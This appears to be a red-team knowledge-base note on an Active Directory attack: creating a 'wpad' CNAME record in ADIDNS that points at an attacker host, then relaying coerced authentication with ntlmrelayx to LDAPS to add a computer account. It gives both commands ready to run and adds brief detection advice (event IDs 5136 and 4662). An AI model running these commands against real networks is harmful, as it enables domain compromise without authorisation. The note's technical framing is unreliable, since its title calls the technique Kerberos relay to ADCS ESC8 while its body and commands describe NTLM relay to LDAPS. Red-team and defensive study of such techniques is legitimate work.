---
note_id: AD-2-02
title: "Kerberos CNAME-abuse relay to ADCS (ESC8)"
type: technique
phase: initial
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [impacket]
canvas_node_id: a48ca0acda38
tags: [active-directory, technique, phase/initial, mitre/T1649]
---

# Kerberos CNAME-abuse relay to ADCS (ESC8)

**MITRE:** `T1649`  |  **Phase:** `initial`  |  **Tools:** `impacket`
> **Detection:** Unexpected DNS CNAME changes; certificate issuance outside normal workflow.

---

### Affected object / attribute
**ADIDNS zone / record** (`MicrosoftDNS`), default `Authenticated Users` create rights in some configurations.

### Concept (deep)
Create a **CNAME** pointing at the attacker, then coercion sends a privileged host’s auth to the attacker → relay. Pairs with **mitm6** / **ntlmrelayx**.

### Commands
```bash
# ── Create a CNAME via PowerMad ──────────────────────────────────────
Invoke-DNSUpdate -DNSType CNAME -Name 'wpad' -Data 'attacker.corp.local'

# ── Relay to LDAPS ───────────────────────────────────────────────────
ntlmrelayx.py -t ldaps://10.10.10.5 --add-computer
```

### Detection
**5136** on `MicrosoftDNS`; **4662** zone writes; disable insecure dynamic updates.

---

## Connections
- **Parent MOC:** [[02 - Initial Access & Foothold]]
- **Upstream / Prerequisites:** [[Coerced authentication to NTLM relay]] *(CNAME / ESC8)*
- **Downstream / Next Steps:** [[M2 - Domain Foothold]] *(cert / auth)*
- **Tools Used:** [[impacket]]
- **Visual Map:** [[AD.canvas]]
